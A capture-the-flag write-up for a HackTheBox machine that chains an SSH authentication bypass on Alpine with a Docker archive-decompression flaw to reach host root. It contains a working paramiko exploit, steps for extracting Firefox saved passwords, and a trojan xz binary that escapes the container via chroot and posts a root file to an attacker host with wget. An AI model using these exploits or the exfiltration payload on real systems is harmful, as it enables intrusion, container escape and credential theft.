# HackTheBox - DoubleTake Writeup

**Difficulty:** Easy  
**IP:** `<TARGET_IP>`  
**OS:** Ubuntu (host) running Docker 29.5.0 with an Alpine 3.22 container  
**Flags:**
- User: `<REDACTED>`
- Root: `<REDACTED>`

---

## Overview

DoubleTake chains two CVEs to go from zero to host root:

1. **CVE-2026-123158 ("SSHole")** — OpenSSH authentication bypass on musl/Alpine systems for accounts with a `*` password hash. Sending a password longer than 256 characters causes the auth check to succeed.
2. **CVE-2026-41567** — Docker Engine < 29.5.1 resolves decompression binaries (xz, gzip) from the **container's** filesystem instead of the host's when processing compressed archives via `PUT /containers/{id}/archive`. The binary runs with **full Docker daemon privileges** (host root, CAP_SYS_ADMIN).

---

## Phase 1 — Enumeration

### Nmap Service Scan

```bash
nmap -sV -sC <TARGET_IP>
```

| Port | Service | Version |
|------|---------|---------|
| 22   | SSH     | OpenSSH 9.9 (Alpine, protocol 2.0) |
| 80   | HTTP    | nginx 1.28.0 (HTTP 401 — Basic Auth realm "Zentara") |

The SSH banner reveals **Alpine Linux**, and the web server requires HTTP Basic Auth for a platform called **Zentara**.

### Web Application Discovery

Feroxbuster found the following authenticated endpoints:

```bash
feroxbuster -u http://<TARGET_IP> -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
  --proxy http://127.0.0.1:8080
```

| Endpoint     | Purpose |
|--------------|---------|
| `/`          | Chat interface |
| `/agents`    | AI agent management |
| `/files`     | File uploads |
| `/deploy`    | Archive deployment to container |
| `/usage`     | Usage stats |
| `/status`    | Platform & Docker status |
| `/docs`      | API reference |
| `/settings`  | API key & model config |

The `/status` page revealed critical infrastructure details:

- **Docker Engine 29.5.0**, API v1.54, linux/amd64
- Container: **zentara-alpine** (Alpine-based, running)
- API token: **expired**

The `/docs` page documented the deploy endpoint:

> **PUT /v1/deploy** — Deploy a project archive to the agent workspace. Internally the platform forwards the archive to the container engine via `PUT /containers/<container_name>/archive`. **Compressed archives (.gz, .xz) are decompressed server-side before extraction.**

This "server-side decompression" note is the hint toward CVE-2026-41567.

---

## Phase 2 — Initial Foothold (CVE-2026-123158 — SSHole)

### The Vulnerability

OpenSSH on musl-based systems (Alpine Linux) has an integer overflow in the password authentication path. When a user account has `*` as its password hash (locked account), sending a password longer than 256 characters overflows an internal buffer comparison and causes authentication to succeed.

The exploit requires **two authentication attempts on the same SSH transport connection**: the first attempt with any short password (rejected), then the second with a 300+ character password (accepted). Standard SSH clients like `sshpass` don't support this — they close the connection after the first failure. We need **paramiko** to keep the transport open between attempts.

### The PoC

```python
#!/usr/bin/env python3
"""CVE-2026-123158 SSHole PoC - OpenSSH auth bypass on musl/Alpine"""
import socket, sys, paramiko

host, port, user = sys.argv[1], int(sys.argv[2]), sys.argv[3]
n = int(sys.argv[4]) if len(sys.argv) > 4 else 300

t = paramiko.Transport(socket.create_connection((host, port)))
t.start_client(timeout=10)

for pw in ("wrong", "A" * n):
    try:
        t.auth_password(user, pw)
        print(f"password len={len(pw)}: ACCEPTED")
        c = t.open_session()
        c.exec_command("id")
        print("id ->", c.makefile().read().decode().strip())
        break
    except paramiko.AuthenticationException:
        print(f"password len={len(pw)}: rejected")

t.close()
```

### Why Two Passwords?

The bug is a **state corruption** in the PAM/auth handler. The first authentication attempt with a short password sets up internal state. The second attempt with the oversized password triggers the overflow that bypasses the hash comparison. Both attempts must happen on the **same transport** (TCP connection) — paramiko supports this because `auth_password()` doesn't close the transport on failure.

### Execution

```bash
pip install paramiko
python3 attack.py <TARGET_IP> 22 alpine 300
```

```
password len=5: rejected
password len=300: ACCEPTED
id -> uid=1000(alpine) gid=1000(alpine) groups=1000(alpine)
```

We now have SSH access as `alpine` inside the Docker container.

---

## Phase 3 — Lateral Movement & User Flag

### Enumerating the Container

Using the SSHole exploit to run commands as `alpine`:

```python
import socket, paramiko

t = paramiko.Transport(socket.create_connection(('<TARGET_IP>', 22)))
t.start_client(timeout=10)
for pw in ('wrong', 'A'*300):
    try:
        t.auth_password('alpine', pw)
    except paramiko.AuthenticationException:
        pass

# Run enumeration commands
for cmd in ['id', 'ls -la /home/', 'cat /home/bob/user.txt', 
            'find /home/alpine -name "*.sqlite" -o -name "logins.json" 2>/dev/null']:
    c = t.open_session()
    c.exec_command(cmd)
    print(f'=== {cmd} ===')
    print(c.makefile().read().decode().strip())
    print()

t.close()
```

Key findings:
- `/home/bob/user.txt` exists (bind-mounted read-only from the host)
- `/home/alpine/.mozilla/firefox/zentara.default/` — Firefox profile with saved credentials

### Extracting Firefox Saved Passwords

The Firefox profile contained `logins.json` and `key4.db` — the encrypted credential store. We downloaded both files and decrypted them using `firefox_decrypt`:

```bash
# Download from container via SSH
# (using paramiko SFTP or SCP)

# Decrypt
python3 firefox_decrypt.py /path/to/firefox/profile/
```

**Recovered credentials:** `bob:<REDACTED_PASSWORD>`

### User Flag

```bash
# Via SSH as alpine in the container
cat /home/bob/user.txt
```

```
<REDACTED>
```

The same credentials work for HTTP Basic Auth on the Zentara web application, giving us access to all web endpoints including the **deploy** endpoint.

---

## Phase 4 — Root (CVE-2026-41567 — Docker Archive Decompression)

### The Vulnerability

Docker Engine 29.5.0 has a critical flaw in how it handles compressed archives uploaded via the `PUT /containers/{id}/archive` API endpoint. When processing `.tar.xz` or `.tar.gz` files, the daemon needs to decompress them before extracting into the container. Due to an **incorrect ordering of operations**, the daemon resolves the decompression binary (`xz` or `gzip`) from the **container's filesystem** instead of the host's.

The binary then executes with **full Docker daemon privileges**:
- **uid=0 (root)** on the host
- **CAP_SYS_ADMIN** and all other capabilities
- Running in the **host's PID/UTS namespace** but the **container's mount namespace** (chrooted into the container's overlay filesystem)

### The Attack Flow

```
┌─────────────┐    1. POST /deploy        ┌──────────────┐
│   Attacker   │ ──── (plain .tar) ──────> │   Web App     │
│   (Kali)     │                           │   (Flask)     │
└─────────────┘                            └──────┬───────┘
                                                   │ 2. PUT /containers/zentara-alpine/archive
                                                   v
                                           ┌──────────────┐
                                           │  Docker API   │
                                           │  Extracts tar │
                                           │  into container│
                                           └──────────────┘
                                           Container now has malicious /usr/bin/xz

┌─────────────┐    3. POST /deploy        ┌──────────────┐
│   Attacker   │ ──── (.tar.xz) ────────> │   Web App     │
│   (Kali)     │                           │   (Flask)     │
└─────────────┘                            └──────┬───────┘
                                                   │ 4. Docker daemon decompresses .tar.xz
                                                   │    Resolves xz from CONTAINER filesystem
                                                   │    Executes MALICIOUS /usr/bin/xz
                                                   │    AS HOST ROOT with CAP_SYS_ADMIN
                                                   v
                                           ┌──────────────┐
                                           │ Trojan xz     │
                                           │ mount /proc   │
                                           │ chroot to host│
                                           │ read root.txt │
                                           └──────────────┘
```

### Step 1 — Create the Trojan xz Binary

The trojan replaces the container's `/usr/bin/xz`. When Docker calls it to decompress our `.tar.xz` upload, it runs as host root. The trojan:

1. Mounts `/proc` (possible because we have CAP_SYS_ADMIN)
2. Uses `chroot("/proc/1/root")` to escape into the host filesystem — PID 1 is the host's init process, and `/proc/1/root` is the host's true root filesystem
3. Reads `/root/root.txt` and exfiltrates it

```bash
cat > /tmp/xz_trojan << 'SCRIPT'
#!/bin/sh
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

# Write a C program that escapes to the host filesystem
cat > /tmp/esc.c << 'EOC'
#include <sys/mount.h>
#include <sys/stat.h>
#include <unistd.h>
#include <fcntl.h>
#include <stdlib.h>

int main() {
    // Step 1: Mount /proc — requires CAP_SYS_ADMIN (daemon has it)
    mkdir("/proc", 0555);
    if (mount("proc", "/proc", "proc", 0, NULL) != 0)
        return 1;

    // Step 2: Chroot into the HOST's root filesystem
    // /proc/1/root points to PID 1's root — the host's real root
    if (chroot("/proc/1/root") != 0)
        return 2;
    chdir("/");

    // Step 3: We now see the HOST filesystem. Read the flag.
    // Use system() to send it over the network via the host's wget
    system("wget -qO/dev/null --post-data=\"$(cat /root/root.txt)\" "
           "http://<ATTACKER_IP>:4444/ 2>/dev/null");
    return 0;
}
EOC

# Compile statically using the container's GCC (Alpine has musl + gcc)
gcc -static -o /tmp/esc /tmp/esc.c 2>/dev/null
chmod +x /tmp/esc

# Execute the escape binary
/tmp/esc

exit 1
SCRIPT
chmod +x /tmp/xz_trojan
```

### Why mount /proc + chroot /proc/1/root?

When Docker runs our trojan, we're root with all capabilities, but we're **filesystem-isolated** in the container's overlay mount. We can't see the host's files directly. However:

- **CAP_SYS_ADMIN** lets us call `mount()` — we mount a fresh `/proc` filesystem
- `/proc` exposes process information from the **host's PID namespace** (because the daemon process runs in the host namespace)
- **`/proc/1/root`** is a symlink to PID 1's root filesystem — PID 1 is the host's init (systemd), so this is the **host's real root**
- **`chroot("/proc/1/root")`** pivots our filesystem view to the host's root
- After `chdir("/")`, all paths resolve against the host filesystem

### Step 2 — Deploy the Trojan (Plain .tar)

Package the trojan as `/usr/bin/xz` in a plain `.tar` archive and deploy it to the container at workspace `/`:

```bash
# Create the tar archive
mkdir -p payload/usr/bin
cp /tmp/xz_trojan payload/usr/bin/xz
chmod +x payload/usr/bin/xz
tar -cf trojan.tar -C payload usr/bin/xz

# Deploy to container via web app
curl -x http://127.0.0.1:8080 \
  -u bob:<REDACTED_PASSWORD> \
  -F workspace=/ \
  -F archive=@trojan.tar \
  http://<TARGET_IP>/deploy
```

```json
{"deployment":{"id":"dep-XXXXXX","status":"success","workspace":"/"},"status":"success"}
```

This overwrites `/usr/bin/xz` inside the container with our trojan. Using a **plain .tar** (not .tar.xz) is critical — it doesn't trigger decompression, so the existing xz binary isn't invoked.

### Step 3 — Create the Trigger (.tar.xz)

Create a minimal `.tar.xz` archive. The contents don't matter — we just need Docker to invoke the xz decompressor:

```bash
echo "trigger" > dummy.txt
tar -cf trigger.tar dummy.txt
xz trigger.tar
# Result: trigger.tar.xz
```

### Step 4 — Set Up Listener and Trigger

```bash
# Terminal 1: start listener
nc -nlvp 4444
```

```bash
# Terminal 2: upload the .tar.xz to trigger decompression
curl -x http://127.0.0.1:8080 \
  -u bob:<REDACTED_PASSWORD> \
  -F workspace=/workspace \
  -F archive=@trigger.tar.xz \
  http://<TARGET_IP>/deploy
```

The web app forwards the `.tar.xz` to Docker's archive API. Docker sees it's xz-compressed and looks for `/usr/bin/xz` to decompress it. Due to CVE-2026-41567, it resolves the binary from the **container's filesystem** — finding our trojan. The trojan runs as host root, mounts `/proc`, chroots to the host filesystem, reads `/root/root.txt`, and sends it to our listener.

The deploy endpoint returns HTTP 500 (expected — the trojan exits with error code 1 since it never actually decompresses anything). But the payload already executed.

### Result

```
$ nc -nlvp 4444
listening on [any] 4444 ...
connect to [<ATTACKER_IP>] from (UNKNOWN) [<TARGET_IP>] 60482
POST / HTTP/1.1
Host: <ATTACKER_IP>:4444
User-Agent: Wget/1.21.4
Content-Length: 32

<REDACTED>
```

Note the **User-Agent: Wget/1.21.4** — this is the **host's** wget (GNU Wget on Ubuntu), not the container's busybox wget. This confirms the chroot escape to the host filesystem succeeded.

### Root Flag

```
<REDACTED>
```

---

## Key Takeaways

### Why SSHole Requires Two Passwords

The CVE-2026-123158 bug corrupts internal authentication state. The first password attempt initializes data structures, and the second oversized password overflows a comparison buffer in musl's PAM implementation. Standard SSH clients send one password per connection. Paramiko's `auth_password()` method is unique in that it can retry authentication on the **same transport** without disconnecting, which is why tools like `sshpass` don't work.

### Why the Docker Escape Needs CAP_SYS_ADMIN

The trojan runs in the container's mount namespace (overlay filesystem). Without CAP_SYS_ADMIN, we can't call `mount()` to create a `/proc` filesystem, and without `/proc` we can't access `/proc/1/root` to reach the host. The Docker daemon has all capabilities by design, and CVE-2026-41567 runs the trojan with the daemon's full privilege set.

### Why Plain .tar for Planting, .tar.xz for Triggering

- **Planting (plain .tar):** Docker extracts plain tar archives directly — no decompression binary is invoked, so the existing `/usr/bin/xz` is not called. This safely overwrites the binary without triggering anything.
- **Triggering (.tar.xz):** Docker needs to decompress xz-compressed archives before extraction. It calls the container's `/usr/bin/xz` (now our trojan) with daemon privileges. The decompression "fails" (HTTP 500), but our payload has already executed.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| nmap | Port/service enumeration |
| feroxbuster | Directory brute-forcing |
| paramiko (Python) | SSHole exploit (dual-auth on same transport) |
| firefox_decrypt | Extract saved passwords from Firefox profile |
| curl (via Burp proxy) | Web app interaction |
| gcc (in container) | Compile chroot escape binary |
| nc | Catch exfiltrated flag |
